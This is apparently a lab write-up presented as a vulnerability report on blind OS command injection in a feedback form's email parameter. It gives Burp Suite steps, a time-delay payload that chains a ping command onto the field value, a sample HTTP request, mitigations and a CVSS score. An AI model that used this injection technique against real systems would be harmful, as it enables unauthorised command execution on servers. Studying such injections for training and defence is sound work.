# Title: Blind OS Command Injection in Feedback Function (Time Delays)

## Description
The application is vulnerable to blind OS Command Injection in the "Submit feedback" functionality. The submitted parameters (notably `email`) are passed to a shell command on the server. Unlike the simple case, the command output is **not** returned in the response, making the vulnerability *blind*.

The presence of the vulnerability can be confirmed by injecting a command that introduces a measurable time delay (e.g., `ping`), and observing that the server's response is delayed accordingly.

## Steps to Exploit
1. Navigate to the "Submit feedback" page and submit a normal feedback message.
2. Intercept the `POST /feedback/submit` request in Burp Suite.
3. Locate an injectable parameter (the `email` parameter).
4. Modify its value to inject a blocking command that triggers a 10-second delay:
   `email=x||ping+-c+10+127.0.0.1||`
5. Forward the request and measure the response time.
6. Observe that the response is delayed by approximately 10 seconds, confirming command execution.

## Proof of Concept

**Payload (email parameter, URL-encoded):**
```
x||ping+-c+10+127.0.0.1||
```

**Request:**
```
POST /feedback/submit HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=TOKEN&name=test&email=x||ping+-c+10+127.0.0.1||&subject=test&message=test
```

**Original Command (conceptual):**
```bash
mail -s "subject" feedback@vuln-app.net -aFrom:x@x.com
```

**Modified Command (conceptual):**
```bash
mail ... x || ping -c 10 127.0.0.1 || ...
```

The `||` (OR) operators ensure the injected `ping` runs even if the preceding/following command tokens fail. `ping -c 10 127.0.0.1` blocks for ~10 seconds, delaying the HTTP response — a reliable blind oracle confirming code execution.

![2201](images/2201.png)
![2202](images/2202.png)
![2203](images/2203.png)

## Impact
- Confirmed arbitrary command execution on the server, despite no command output being returned.
- Can be escalated to full Remote Code Execution and data exfiltration via out-of-band channels or output redirection.
- Compromise of the host operating system in the application's context.
- Complete loss of confidentiality, integrity, and availability.

## Mitigation / Remediation
1. Avoid invoking OS shell commands from application code; prefer safe native APIs (e.g., a mail library).
2. Use APIs that pass arguments as a separate array without shell interpretation.
3. Apply strict allow-list validation on all user-supplied fields (valid email format for `email`).
4. Run the application with least privilege.
5. Monitor for anomalous outbound connections and abnormal response latency.

## CVSS Score
**CVSS v3.1 Score: 9.8 (Critical)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

### CVSS Justification
- **Attack Vector: Network** — Exploitable remotely via an HTTP request.
- **Attack Complexity: Low** — A single payload reliably proves execution.
- **Privileges Required: None** — No authentication required.
- **User Interaction: None** — No user action required.
- **Scope: Unchanged** — Execution within the application's host context.
- **Confidentiality Impact: High** — Leads to arbitrary file/credential disclosure.
- **Integrity Impact: High** — Attacker can modify system state.
- **Availability Impact: High** — Attacker can disrupt the host.
